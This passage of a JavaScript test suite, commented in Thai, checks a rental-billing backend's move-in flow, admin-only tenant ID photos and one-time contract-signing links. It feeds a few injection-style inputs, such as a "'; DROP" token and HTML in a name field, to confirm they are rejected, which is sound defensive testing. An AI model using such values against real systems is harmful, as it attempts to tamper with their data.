  check('คำสั่งมีเส้นทาง · prefill ไม่ใช่คำสั่งเขียน · meter.save = WRITE+MUTATING ไม่ใช่ ADMIN_ONLY', [typeof API_ROUTES['movein.prefill'], typeof API_ROUTES['movein.meter.save'], WRITE_ACTIONS.test('movein.prefill'), WRITE_ACTIONS.test('movein.meter.save') && MUTATING_ACTIONS.test('movein.meter.save'), ADMIN_ONLY_ACTIONS.test('movein.meter.save')], ['function', 'function', false, true, false]);
  check('ใช้ไม่ได้นอก Cloudflare', (() => { onCloudflare_ = _cfHost; const r = [as('movein.prefill', { room: '311' }).ok, as('movein.meter.save', { tenancyId: 'x', elec: 1 }).ok]; onCloudflare_ = () => true; return r; })(), [false, false]);

  // ---- ห้องว่าง: บรรทัดตั้งต้นจากตั้งค่าห้อง ----
  as('billRoom.save', { rooms: ['311'], patch: { rentRoom: 3500, rentFurniture: 500, waterMethod: 'คิดตามจริง', waterRate: 18 } });
  const svc = saveBillService_({ name: 'ค่าส่วนกลางทดสอบ' });
  saveBillRoomServices_({ rooms: ['311'], serviceId: svc.id, amount: 200 });
  const p0 = as('movein.prefill', { room: '311' });
  check('ห้องว่าง: ไม่มีการเข้าพัก · ค่าเช่า/เฟอร์ฯ ตามตั้งค่าห้อง (สตางค์) · ค่าน้ำเป็นหน่วย = ต้องขอเลขน้ำ', [p0.ok, p0.data.tenancy, p0.data.cfg.configured, p0.data.cfg.rentSatang, p0.data.cfg.furnitureSatang, p0.data.cfg.waterUnits, p0.data.cfg.lines.map(l => l.key + ':' + l.satang)], [true, null, true, 350000, 50000, true, ['rent:350000', 'furniture:50000', 'svc-' + svc.id + ':20000']]);
  as('billRoom.save', { rooms: ['312'], patch: { rentRoom: 0, rentFurniture: 0 } });
  check('ห้องที่ยังไม่ตั้งค่าเช่า: ไม่มีบรรทัดตั้งต้น (เจ้าของกรอกเอง)', (r => [r.data.cfg.rentSatang, r.data.cfg.lines.length])(as('movein.prefill', { room: '312' })), [0, 0]);
  check('ผู้ดูอย่างเดียวเรียก prefill/meter.save ไม่ได้', [vw('movein.prefill', { room: '311' }).ok, vw('movein.meter.save', { tenancyId: 'x', elec: 1 }).ok], [false, false]);
  check('ห้องไม่มีในทะเบียน → error', as('movein.prefill', { room: '999' }).ok, false);

  // ---- สร้างการเข้าพัก แล้วอ่านสถานะ ----
  const tn = as('tenancy.save', { record: { room: '311', tenant: { name: 'ผู้เช่าตัวช่วย' }, moveInDate: '2026-12-03', contractStart: '2026-12-03', contractMonths: 12 } }).data.tenancy.id;
  const p1 = as('movein.prefill', { tenancyId: tn });
  check('มีการเข้าพัก: เดือน = เดือนวันเข้าพัก · สถานะขั้นตอนยังว่างหมด · บรรทัดมีชื่อห้อง/เดือน', [p1.data.month, p1.data.tenancy.id === tn, p1.data.steps, p1.data.cfg.lines[0].label.indexOf('311') >= 0, p1.data.meters.elec, p1.data.meters.water, p1.data.condition.saved],
    ['2026-12', true, { tenant: true, contract: true, meter: false, condition: false, riDraft: false, rdDraft: false, riIssued: false, rdIssued: false }, true, null, null, false]);
  check('prefill ด้วยห้อง (ไม่ส่ง tenancyId) เจอการเข้าพักที่ active', as('movein.prefill', { room: '311' }).data.tenancy.id, tn);

  // ---- มิเตอร์แรกเข้า ----
  const m0 = meterCount();
  const m1 = as('movein.meter.save', { tenancyId: tn, elec: '1,234', water: '56' });
  const mrows = readRows_(SHEETS.BILL_METERS).filter(r => r.room === '311');
  check('บันทึกมิเตอร์แรกเข้า: จุด "ตั้งต้น" ไฟ+น้ำ เดือน 2026-12 · วันอ่าน = วันเข้าพัก', [m1.ok, meterCount() - m0, mrows.map(r => [r.kind, r.type, r.month, Number(r.value), r.readAt].join('|')).sort()], [true, 2, ['น้ำ|ตั้งต้น|2026-12|56|2026-12-03', 'ไฟ|ตั้งต้น|2026-12|1234|2026-12-03']]);
  const t1 = readRows_(SHEETS.TENANCIES).filter(r => r.id === tn)[0];
  check('จดข้อความมิเตอร์ลงการเข้าพัก (meterElecIn/WaterIn) · สถานะขั้นมิเตอร์เป็นแล้ว', [t1.meterElecIn, t1.meterWaterIn, as('movein.prefill', { tenancyId: tn }).data.steps.meter, m1.data.meters.elec.value, m1.data.meters.water.value], ['1234', '56', true, 1234, 56]);
  const m2 = as('movein.meter.save', { tenancyId: tn, elec: '1240' });
  check('แก้เลขไฟ → ทับจุดเดิม ไม่เพิ่มแถว · น้ำไม่ถูกแตะ · เก็บประวัติ', [m2.ok, meterCount() - m0, m2.data.meters.elec.value, m2.data.meters.water.value, JSON.parse(readRows_(SHEETS.BILL_METERS).filter(r => r.room === '311' && r.kind === 'ไฟ')[0].history || '[]').length], [true, 2, 1240, 56, 1]);
  check('เลขผิดรูปแบบ/ว่างทั้งคู่/ไม่มีการเข้าพัก → ปฏิเสธ · ไม่เพิ่มแถว', [as('movein.meter.save', { tenancyId: tn, elec: '12.5' }).ok, as('movein.meter.save', { tenancyId: tn }).ok, as('movein.meter.save', { tenancyId: tn, elec: '-3' }).ok, as('movein.meter.save', { tenancyId: 'TC-none', elec: 5 }).ok, meterCount() - m0], [false, false, false, false, 2]);
  const tnNoDate = as('tenancy.save', { record: { room: '312', tenant: { name: 'ผู้เช่าไม่มีวัน' } } }).data.tenancy.id;
  check('การเข้าพักที่ยังไม่มีวันที่เข้าพัก → บอกให้บันทึกสัญญาก่อน', (r => [r.ok, /วันที่เข้าพัก/.test(r.error || '')])(as('movein.meter.save', { tenancyId: tnNoDate, elec: 5 })), [false, true]);
  check('ผู้แก้ไข (ไม่ใช่ผู้ดูแล) บันทึกมิเตอร์ได้', ed('movein.meter.save', { tenancyId: tn, water: '60' }).ok, true);

  // ---- สภาพห้อง + ใบ RI/RD → สถานะขั้นตอน ----
  as('roomCond.save', { tenancyId: tn, items: [{ label: 'แอร์', present: true, ok: true }] });
  const d1 = as('movein.draft.save', { record: { tenancyId: tn, kind: 'RI', lines: p1.data.cfg.lines } });
  const d2 = as('movein.draft.save', { record: { tenancyId: tn, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: 300000 }, { key: 'other', label: 'หักค่าจองห้องพัก', satang: -50000 }] } });
  const p2 = as('movein.prefill', { tenancyId: tn });
  check('หลังมีสภาพห้อง + ร่าง RI/RD: สถานะขั้นถูกต้อง · ใบในรายการ 2 ใบ', [p2.data.steps.condition, p2.data.steps.riDraft, p2.data.steps.rdDraft, p2.data.steps.riIssued, p2.data.receipts.length, p2.data.receipts.find(r => r.kind === 'RD').amountSatang], [true, true, true, false, 2, 250000]);
  const cf = as('movein.confirm', { id: d1.data.receipt.id, payDate: '2026-12-03', channel: 'เงินสด', expectUpdatedAt: d1.data.receipt.updatedAt });
  const p3 = as('movein.prefill', { tenancyId: tn });
  check('ยืนยัน RI แล้ว: riIssued = true · riDraft = false · RD ยังเป็นร่าง', [cf.ok, p3.data.steps.riIssued, p3.data.steps.riDraft, p3.data.steps.rdDraft], [true, true, false, true]);
  check('ใบที่ยกเลิกไม่นับเป็นความคืบหน้า', (() => { as('movein.cancel', { id: d2.data.receipt.id, reason: 'ทดสอบยกเลิก' }); const s = as('movein.prefill', { tenancyId: tn }).data.steps; return [s.rdDraft, s.rdIssued]; })(), [false, false]);
  const pv = vw('movein.prefill', { tenancyId: tn });
  check('ผู้ดูอย่างเดียวอ่านสถานะไม่ได้ (ปิดทั้งก้อน)', pv.ok, false);

  deleteBillService_(svc.id);
  [SHEETS.MOVEIN_RECEIPTS, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.ROOM_CONDITIONS, SHEETS.BILL_METERS].forEach(clearSheet_);
  readRows_(SHEETS.FINANCE).filter(f => /^RI\d{12}/.test(String(f.note || ''))).forEach(f => deleteFinance_(f.id));
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
}

console.log('\n── 2c-6. รูปบัตรประชาชนผู้เช่า TenantDocs (ADMIN เท่านั้น · ไม่ออกนอกระบบ) ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const login = u => api('auth.login', { username: u, password: 'TestPass#2026' }).data.session;
  const edS = login('invedit'), vwS = login('rptview');
  const ed = (action, p) => api(action, Object.assign({ _session: edS }, p || {}));
  const vw = (action, p) => api(action, Object.assign({ _session: vwS }, p || {}));
  [SHEETS.TENANT_DOCS, SHEETS.ROOM_CONDITIONS, SHEETS.TENANCIES, SHEETS.TENANTS].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
  const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';
  const tn = as('tenancy.save', { record: { room: '211', tenant: { name: 'ผู้เช่าบัตร', phone: '0811110000' }, moveInDate: '2026-12-01', contractStart: '2026-12-01', contractMonths: 12 } }).data.tenancy;
  const TID = findRow_(SHEETS.TENANCIES, tn.id).tenantId;

  check('TenantDocs อยู่ใน BILL_SHEETS · ไม่ซิงก์ · มีเส้นทางครบ', [BILL_SHEETS.indexOf('TenantDocs') >= 0, syncable_('TenantDocs'), ['list', 'save', 'openLogged', 'delete'].map(v => typeof API_ROUTES['tenantDoc.' + v])], [true, false, ['function', 'function', 'function', 'function']]);
  check('ทุกคำสั่ง tenantDoc.* = ADMIN_ONLY · openLogged/save/delete = WRITE+MUTATING', [['list', 'save', 'openLogged', 'delete'].map(v => ADMIN_ONLY_ACTIONS.test('tenantDoc.' + v)), ['save', 'openLogged', 'delete'].map(v => WRITE_ACTIONS.test('tenantDoc.' + v) && MUTATING_ACTIONS.test('tenantDoc.' + v))], [[true, true, true, true], [true, true, true]]);

  // ---- ผู้แก้ไข/ผู้ดู ทำอะไรไม่ได้เลย ----
  const neg = (f) => ['list', 'save', 'openLogged', 'delete'].map(v => f('tenantDoc.' + v, { tenantId: TID, id: 'x', dataUrl: PNG }).ok);
  check('ผู้แก้ไข/ผู้ดูอย่างเดียว เรียก tenantDoc.* ไม่ได้ทุกคำสั่ง', [neg(ed), neg(vw)], [[false, false, false, false], [false, false, false, false]]);
  check('ฟังก์ชันภายในตรวจสิทธิ์ซ้ำ (ส่งบทบาทผู้แก้ไข → ปฏิเสธ)', [ROLE.EDITOR, ROLE.VIEWER].map(r => { try { tenantDocList_({ tenantId: TID, role: r }); return 'ok'; } catch (e) { return 'err'; } }), ['err', 'err']);

  // ---- อัปโหลด/รายการ ----
  const up = as('tenantDoc.save', { tenantId: TID, dataUrl: PNG });
  check('ผู้ดูแลอัปโหลดได้ · รหัสรูปภายในขึ้นต้น PID- · ไม่ส่งรหัสรูปออกในรายการ', [up.ok, readRows_(SHEETS.TENANT_DOCS).length, /^PID-/.test(readRows_(SHEETS.TENANT_DOCS)[0].blobRef), JSON.stringify(up.data).indexOf('PID-') < 0], [true, 1, true, true]);
  const ls = as('tenantDoc.list', { tenantId: TID });
  check('รายการ: มีรูปที่แนบ · ไม่มีข้อมูลรูป · history มี "อัปโหลด"', [ls.ok, ls.data.docs.length, JSON.stringify(ls.data).indexOf('base64') < 0, ls.data.docs[0].history.map(h => h.action)], [true, 1, true, ['อัปโหลด']]);
  check('ปฏิเสธ: ผู้เช่าไม่มี · ไฟล์ไม่ใช่รูป · ใหญ่เกิน', [as('tenantDoc.save', { tenantId: 'TN-none', dataUrl: PNG }).ok, as('tenantDoc.save', { tenantId: TID, dataUrl: 'data:text/html;base64,PGI+' }).ok, as('tenantDoc.save', { tenantId: TID, dataUrl: 'data:image/png;base64,' + 'A'.repeat(BILL_FILE_MAX_BYTES * 2) }).ok], [false, false, false]);
  const refId = readRows_(SHEETS.TENANT_DOCS)[0].blobRef;

  // ---- ทางเปิดรูปด้วยรหัสดิบ ต้องปิดทุกบทบาท ----
  check('billFile.get ด้วยรหัส PID- → ปฏิเสธทุกบทบาท (ผู้ดูแล/ผู้แก้ไข/ผู้ดู)', [as, ed, vw].map(f => f('billFile.get', { id: refId }).ok), [false, false, false]);
  check('billFileExists_ เป็นเท็จสำหรับ PID- · ใช้เป็นรูปสภาพห้องไม่ได้', [billFileExists_(refId), as('roomCond.save', { tenancyId: tn.id, items: [{ label: 'แอร์', present: true, ok: true, photos: [refId] }] }).ok], [false, false]);

  // ---- เปิดดู (จดประวัติ) ----
  const op = as('tenantDoc.openLogged', { id: up.data.doc.id });
  check('เปิดดู: ได้รูป · จดประวัติ "เปิดดู" ลงแถว', [op.ok, op.data.mime, op.data.data.length > 10, findRow_(SHEETS.TENANT_DOCS, up.data.doc.id).history.indexOf('เปิดดู') >= 0], [true, 'image/png', true, true]);
  check('บันทึกกิจกรรมของระบบไม่มีเลขบัตร/รหัสรูป', readRows_(SHEETS.LOG).every(a => String(a.detail || '').indexOf('PID-') < 0), true);

  // ---- ไฟล์สำรอง ----
  const dump = billBackupDump_();
  check('ไฟล์สำรองไป Drive: ไม่มีตาราง TenantDocs · มีป้าย excluded · ไม่มีรหัส PID- ที่ไหนเลย', [SHEETS.TENANT_DOCS in dump.sheets, dump.privacy && dump.privacy[SHEETS.TENANT_DOCS], JSON.stringify(dump).indexOf('PID-') < 0], [false, 'excluded', true]);
  check('รหัส PID- ที่ยังมีแถวใช้งาน = tenantDocLiveRefs_ นับว่ายังใช้', [tenantDocLiveRefs_([refId, 'PID-zzz']), tenantDocLiveRefs_([])], [{ [refId]: true }, {}]);

  // ---- ลบ = ลบรูปจริง · แถวคงอยู่ ----
  check('ผู้แก้ไขลบไม่ได้ · รูปยังอยู่', [ed('tenantDoc.delete', { id: up.data.doc.id }).ok, !!billBlobGet_(refId)], [false, true]);
  const dl = as('tenantDoc.delete', { id: up.data.doc.id });
  const rowAfter = findRow_(SHEETS.TENANT_DOCS, up.data.doc.id);
  check('ผู้ดูแลลบ: รูปหายจริง · แถวคงอยู่พร้อม deletedAt · blobRef ว่าง · history มี "ลบ" · รายการว่าง', [dl.ok, billBlobGet_(refId) === null || billBlobGet_(refId) === undefined, !!rowAfter.deletedAt, rowAfter.blobRef, rowAfter.history.indexOf('ลบ') >= 0, as('tenantDoc.list', { tenantId: TID }).data.docs.length], [true, true, true, '', true, 0]);
  check('หลังลบ: เปิดดู/ลบซ้ำไม่ได้ · รหัสเดิมไม่นับว่ายังใช้', [as('tenantDoc.openLogged', { id: up.data.doc.id }).ok, as('tenantDoc.delete', { id: up.data.doc.id }).ok, tenantDocLiveRefs_([refId])], [false, false, {}]);

  // ---- จำกัดจำนวน ----
  const many = [1, 2, 3, 4, 5].map(() => as('tenantDoc.save', { tenantId: TID, dataUrl: PNG }).ok);
  check('แนบได้สูงสุดต่อผู้เช่า (4) · รูปที่ 5 ถูกปฏิเสธ', many, [true, true, true, true, false]);

  [SHEETS.TENANT_DOCS, SHEETS.ROOM_CONDITIONS, SHEETS.TENANCIES, SHEETS.TENANTS].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
}

console.log('\n── 2c-7. เซ็นสัญญาออนไลน์ SignLinks (สาธารณะ · กุญแจ · ใช้ครั้งเดียว) + แก้ตามรีวิวข้อ F ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const login = u => api('auth.login', { username: u, password: 'TestPass#2026' }).data.session;
  const edS = login('invedit'), vwS = login('rptview');
  const ed = (action, p) => api(action, Object.assign({ _session: edS }, p || {}));
  const vw = (action, p) => api(action, Object.assign({ _session: vwS }, p || {}));
  [SHEETS.SIGN_LINKS, SHEETS.TENANT_DOCS, SHEETS.ROOM_CONDITIONS, SHEETS.TENANCIES, SHEETS.TENANTS].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
  const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';
  const SIGPNG = 'data:image/png;base64,' + Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), Buffer.alloc(300, 7)]).toString('base64');
  const mk = (room, name) => as('tenancy.save', { record: { room: room, tenant: { name: name, phone: '0811110000' }, moveInDate: '2026-12-01', contractStart: '2026-12-01', contractMonths: 12 } }).data.tenancy;
  const TA = mk('211', 'ผู้เช่าเซ็น เอ'), TB = mk('212', 'ผู้เช่าอื่น บี');
  const photo = saveBillFile_({ dataUrl: PNG }).id;
  as('roomCond.save', { tenancyId: TA.id, items: [{ label: 'แอร์', present: true, ok: false, note: 'มีรอย', photos: [photo] }, { label: 'ตู้', present: true, ok: true }] });
  const pub = (p, ip) => signPublic_(p, { ip: ip || '203.0.113.9', ua: 'UA-test' });
  const resetRate = () => { Object.keys(SIGN_RATE_).forEach(k => delete SIGN_RATE_[k]); };
  const rows = () => readRows_(SHEETS.SIGN_LINKS);

  // ---- โครงสร้าง/สิทธิ์ ----
  check('SignLinks อยู่ใน BILL_SHEETS · ไม่ซิงก์ · เส้นทางครบ', [BILL_SHEETS.indexOf('SignLinks') >= 0, syncable_('SignLinks'), ['issue', 'status', 'cancel'].map(v => typeof API_ROUTES['signLink.' + v])], [true, false, ['function', 'function', 'function']]);
  check('signLink.* = ADMIN_ONLY · issue/cancel = WRITE+MUTATING · status ไม่ใช่คำสั่งเขียน · ไม่มี sign.* ใน API_ROUTES', [['issue', 'status', 'cancel'].map(v => ADMIN_ONLY_ACTIONS.test('signLink.' + v)), ['issue', 'cancel'].map(v => WRITE_ACTIONS.test('signLink.' + v) && MUTATING_ACTIONS.test('signLink.' + v)), WRITE_ACTIONS.test('signLink.status'), Object.keys(API_ROUTES).filter(k => /^sign\./.test(k))], [[true, true, true], [true, true], false, []]);
  const neg = f => ['issue', 'status', 'cancel'].map(v => f('signLink.' + v, { tenancyId: TA.id }).ok);
  check('ผู้แก้ไข/ผู้ดูอย่างเดียว เรียก signLink.* ไม่ได้', [neg(ed), neg(vw)], [[false, false, false], [false, false, false]]);
  check('ฟังก์ชันภายในตรวจสิทธิ์ซ้ำ', [ROLE.EDITOR, ROLE.VIEWER].map(r => { try { signLinkIssue_({ tenancyId: TA.id, role: r }); return 'ok'; } catch (e) { return 'err'; } }), ['err', 'err']);
  check('ใช้ไม่ได้นอก Cloudflare', (() => { onCloudflare_ = _cfHost; const r = [as('signLink.issue', { tenancyId: TA.id }).ok, pub({ action: 'sign.view', token: 'x'.repeat(32) }).ok]; onCloudflare_ = () => true; return r; })(), [false, false]);

  // ---- สร้างลิงก์ ----
  const is1 = as('signLink.issue', { tenancyId: TA.id });
  const tok1 = is1.data.token;
  check('สร้างลิงก์: กุญแจ 32 ตัวอักษร (≥128 บิต) · อายุ 7 วัน · มีแถวเดียว', [is1.ok, /^[A-Za-z0-9]{32}$/.test(tok1), Math.round((new Date(is1.data.expiresAt).getTime() - new Date().getTime()) / 86400000), rows().length], [true, true, 7, 1]);
  check('เก็บเฉพาะแฮช: ไม่มีกุญแจจริงในตาราง · tokenHash = SHA-256 ของกุญแจ', [JSON.stringify(readRows_(SHEETS.SIGN_LINKS)).indexOf(tok1) < 0, rows()[0].tokenHash === signHash_(tok1), rows()[0].tokenHash !== tok1], [true, true, true]);
  check('สถานะ (ผู้ดูแล): active · ไม่มีกุญแจ/แฮชในคำตอบ', (r => [r.data.link.state, JSON.stringify(r.data).indexOf(tok1) < 0, JSON.stringify(r.data).indexOf('tokenHash') < 0])(as('signLink.status', { tenancyId: TA.id })), ['active', true, true]);
  check('สร้างให้ห้องที่ไม่มี/การเข้าพักที่จบแล้ว → ปฏิเสธ', [as('signLink.issue', { tenancyId: 'TC-none' }).ok], [false]);

  // ---- เปิดดู ----
  const v1 = pub({ action: 'sign.view', token: tok1 });
  const vj = JSON.stringify(v1);
  check('sign.view: พร้อมเซ็น · มีสัญญา+สภาพห้อง+แฮช · ไม่มีข้อมูลผู้เช่า/ห้องอื่น · ไม่มี PID-/แฮชกุญแจ', [v1.ok, v1.data.state, v1.data.room, v1.data.contractHtml.length > 100, v1.data.condition.items.length, vj.indexOf('ผู้เช่าอื่น') < 0, vj.indexOf('PID-') < 0, vj.indexOf(signHash_(tok1)) < 0, /^[A-Za-z0-9+\/]+=*$/.test(v1.data.contractHash)], [true, 'ready', '211', true, 2, true, true, true, true]);
  check('สัญญาที่เห็นเป็นของผู้เช่านี้ (ชื่อจริงในสัญญา) · ช่องลายเซ็นผู้เช่ายังว่าง', [v1.data.contractHtml.indexOf('ผู้เช่าเซ็น เอ') >= 0, v1.data.contractHtml.indexOf('ct-sigimg') < 0 || v1.data.contractHtml.indexOf('เซ็นออนไลน์เมื่อ') < 0], [true, true]);
  const ph = pub({ action: 'sign.view', token: tok1, photo: photo });
  check('รูปสภาพห้องดึงผ่านกุญแจได้ · รูปอื่นที่ไม่อยู่ในบันทึก → ไม่พบ', [ph.ok, ph.data.mime, pub({ action: 'sign.view', token: tok1, photo: saveBillFile_({ dataUrl: PNG }).id }).ok], [true, 'image/png', false]);
  // ใส่รูปบัตรเข้าบันทึกสภาพห้องตรง ๆ (ข้ามด่านตรวจ) → ต้องไม่หลุดออกหน้าสาธารณะ
  const pidRef = billBlobPut_('image/png', PNG.split(',')[1], 70, 'PID');
  const rc = readRows_(SHEETS.ROOM_CONDITIONS)[0], rcItems = JSON.parse(rc.items); rcItems[1].photos = [pidRef];
  updateRow_(SHEETS.ROOM_CONDITIONS, rc._row, Object.assign({}, rc, { items: JSON.stringify(rcItems) }));
  const vp = pub({ action: 'sign.view', token: tok1 });
  check('รูปบัตร PID- ไม่หลุด: ไม่อยู่ในคำตอบ · ดึงรูปด้วยรหัสนั้นไม่ได้', [JSON.stringify(vp).indexOf(pidRef) < 0, pub({ action: 'sign.view', token: tok1, photo: pidRef }).ok], [true, false]);
  updateRow_(SHEETS.ROOM_CONDITIONS, readRows_(SHEETS.ROOM_CONDITIONS)[0]._row, Object.assign({}, readRows_(SHEETS.ROOM_CONDITIONS)[0], { items: rc.items }));
  const v1b = pub({ action: 'sign.view', token: tok1 });   // ฉบับเดิมกลับมา
  check('แก้บันทึกกลับแล้วแฮชกลับเป็นค่าเดิม', v1b.data.conditionHash, v1.data.conditionHash);

  // ---- ทางสาธารณะรับแค่ 2 คำสั่ง ----
  check('คำสั่งอื่นผ่านทางสาธารณะไม่ได้ (รวมคำสั่งของระบบ)', ['billFile.get', 'auth.login', 'tenancy.list', 'signLink.issue', 'signLink.status', 'tenantDoc.list', 'sign.admin', '', undefined].map(a => pub({ action: a, token: tok1, id: photo, tenancyId: TA.id, username: 'x' }).ok), [false, false, false, false, false, false, false, false, false]);
  check('กุญแจผิด/รูปแบบผิด/ว่าง → ข้อความกลางเดียวกัน ไม่บอกเหตุ', (() => { const m = ['A'.repeat(32), 'short', '', tok1.slice(0, -1) + (tok1.slice(-1) === 'a' ? 'b' : 'a'), "'; DROP", tok1 + 'x'.repeat(40)].map(t => pub({ action: 'sign.view', token: t }, '198.51.100.7')); return [m.every(r => !r.ok), new Set(m.map(r => r.error)).size]; })(), [true, 1]);
  resetRate();

  // ---- ปฏิเสธการเซ็นที่ไม่ครบ (ลิงก์ยังไม่ถูกใช้) ----
  const sub = (o) => pub(Object.assign({ action: 'sign.submit', token: tok1, consent: true, name: 'ผู้เช่าเซ็น เอ', signature: SIGPNG, contractHash: v1.data.contractHash, conditionHash: v1.data.conditionHash }, o || {}));
  const bigPng = 'data:image/png;base64,' + Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), Buffer.alloc(210 * 1024, 7)]).toString('base64');
  const bads = [sub({ consent: false }), sub({ consent: 'true' }), sub({ name: 'ก' }), sub({ name: '<b>x</b>' }), sub({ signature: PNG.replace('png', 'jpeg') }), sub({ signature: 'data:image/png;base64,AAAA' }), sub({ signature: 'data:image/png;base64,' + Buffer.from('not a png file at all').toString('base64') }), sub({ signature: bigPng }), sub({ signature: 'x' }), sub({ contractHash: 'zzz' }), sub({ conditionHash: 'zzz' })];
  check('เซ็นไม่ครบ/ลายเซ็นผิด/ใหญ่เกิน 200KB/แฮชไม่ตรง → ปฏิเสธทุกกรณี · ลิงก์ยังไม่ถูกใช้', [bads.map(r => r.ok), rows()[0].usedAt, readRows_(SHEETS.BILL_FILES).filter(f => /^SIG-/.test(f.id)).length], [bads.map(() => false), '', 0]);
  check('แฮชไม่ตรง = บอกให้โหลดใหม่ (409)', [sub({ contractHash: 'zzz' }).status], [409]);

  // ---- หมดอายุ / ยกเลิก ----
  const orig = rows()[0];
  updateRow_(SHEETS.SIGN_LINKS, orig._row, Object.assign({}, orig, { expiresAt: new Date(new Date().getTime() - 1000).toISOString() }));
  check('หมดอายุ: view/submit/status', [pub({ action: 'sign.view', token: tok1 }).ok, sub().ok, as('signLink.status', { tenancyId: TA.id }).data.link.state], [false, false, 'expired']);
  updateRow_(SHEETS.SIGN_LINKS, rows()[0]._row, Object.assign({}, rows()[0], { expiresAt: orig.expiresAt }));
  check('คืนอายุแล้วใช้ได้อีก (ยืนยันว่าเมื่อกี้ปฏิเสธเพราะหมดอายุจริง)', pub({ action: 'sign.view', token: tok1 }).ok, true);
  check('ยกเลิกลิงก์: ใช้ไม่ได้ทั้ง view และ submit · ยกเลิกซ้ำ → ไม่มีลิงก์ให้ยกเลิก', [as('signLink.cancel', { tenancyId: TA.id }).ok, pub({ action: 'sign.view', token: tok1 }).ok, sub().ok, as('signLink.cancel', { tenancyId: TA.id }).ok, as('signLink.status', { tenancyId: TA.id }).data.link.state], [true, false, false, false, 'revoked']);

  // ---- ลิงก์ใหม่ยกเลิกลิงก์เก่า · หนึ่งลิงก์ใช้ได้ต่อการเข้าพัก ----
  const tokB1 = as('signLink.issue', { tenancyId: TB.id }).data.token;
  const is2 = as('signLink.issue', { tenancyId: TA.id });
  const tok2 = is2.data.token;
  const is3 = as('signLink.issue', { tenancyId: TA.id });
  const tok3 = is3.data.token;
  check('สร้างใหม่ = ของเก่าใช้ไม่ได้ · ใช้ได้เฉพาะอันล่าสุด · ของห้องอื่นไม่กระทบ', [pub({ action: 'sign.view', token: tok2 }).ok, pub({ action: 'sign.view', token: tok3 }).ok, pub({ action: 'sign.view', token: tokB1 }).ok, rows().filter(r => String(r.tenancyId) === String(TA.id) && !r.revokedAt && !r.usedAt).length], [false, true, true, 1]);
  check('กุญแจของห้องหนึ่งดูสัญญาของอีกห้องไม่ได้', [pub({ action: 'sign.view', token: tokB1 }).data.room, pub({ action: 'sign.view', token: tokB1 }).data.contractHtml.indexOf('ผู้เช่าเซ็น เอ') < 0], ['212', true]);

  // ---- เซ็นสำเร็จ ----
  const v3 = pub({ action: 'sign.view', token: tok3 });
  const ok = pub({ action: 'sign.submit', token: tok3, consent: true, name: '  ผู้เช่าเซ็น   เอ ', signature: SIGPNG, contractHash: v3.data.contractHash, conditionHash: v3.data.conditionHash }, '192.0.2.55');
  const rw = rows().filter(r => r.usedAt)[0];
  check('เซ็นสำเร็จ: signed · เก็บชื่อ (ตัดช่องว่าง) · แฮชตรงที่เห็น · UA · ipHash (ไม่ใช่ IP จริง)', [ok.ok, ok.data.state, rw.signerName, rw.contractHash === v3.data.contractHash, rw.conditionHash === v3.data.conditionHash, rw.userAgent, rw.ipHash.length > 10 && rw.ipHash.indexOf('192.0.2.55') < 0], [true, 'signed', 'ผู้เช่าเซ็น เอ', true, true, 'UA-test', true]);
  const sigBlob = billBlobGet_(rw.signatureBlobRef);
  check('รูปลายเซ็นเก็บเป็น PNG รหัส SIG- (ไม่ใช่ PID-) และเปิดผ่านระบบสำรองปกติได้', [sigBlob && sigBlob.mime, /^SIG-/.test(rw.signatureBlobRef), billBlobIsPrivate_(rw.signatureBlobRef)], ['image/png', true, false]);
  const again = pub({ action: 'sign.view', token: tok3 });
  check('ลิงก์ที่เซ็นแล้ว: แสดงแค่ "เซ็นแล้ว" ไม่มีสัญญา/รูป/ชื่อ', [again.ok, Object.keys(again.data).sort(), JSON.stringify(again).indexOf('ผู้เช่า') < 0], [true, ['signedAt', 'state'], true]);
  const before = readRows_(SHEETS.BILL_FILES).length;
  check('ใช้ครั้งเดียว: เซ็นซ้ำไม่สร้างลายเซ็นใหม่ · ขอรูปหลังเซ็นไม่ได้', [pub({ action: 'sign.submit', token: tok3, consent: true, name: 'คนอื่น', signature: SIGPNG, contractHash: v3.data.contractHash, conditionHash: v3.data.conditionHash }).data.state, readRows_(SHEETS.BILL_FILES).length, rows().filter(r => r.usedAt).length, pub({ action: 'sign.view', token: tok3, photo: photo }).data.state], ['signed', before, 1, 'signed']);
  check('สถานะผู้ดูแล: signed + ชื่อ', (r => [r.data.link.state, r.data.signed.signerName, r.data.signed.hasSignature])(as('signLink.status', { tenancyId: TA.id })), ['signed', 'ผู้เช่าเซ็น เอ', true]);
  check('เซ็นแล้วยกเลิกไม่ได้ (ไม่มีลิงก์ที่ใช้อยู่)', as('signLink.cancel', { tenancyId: TA.id }).ok, false);

  // ---- ลายเซ็นในสัญญา ----
  const cr = as('contract.render', { tenancyId: TA.id });
  const crB = as('contract.render', { tenancyId: TB.id });
  check('สัญญา: เซ็นแล้วขึ้นรูปลายเซ็น + วันที่เซ็นออนไลน์ · ห้องที่ยังไม่เซ็นเป็นช่องว่างเดิม', [/ct-sigimg" alt="ลายเซ็นผู้เช่า"/.test(cr.data.html), cr.data.html.indexOf('เซ็นออนไลน์เมื่อ') >= 0, crB.data.html.indexOf('เซ็นออนไลน์เมื่อ') < 0, /alt="ลายเซ็นผู้เช่า"/.test(crB.data.html)], [true, true, true, false]);
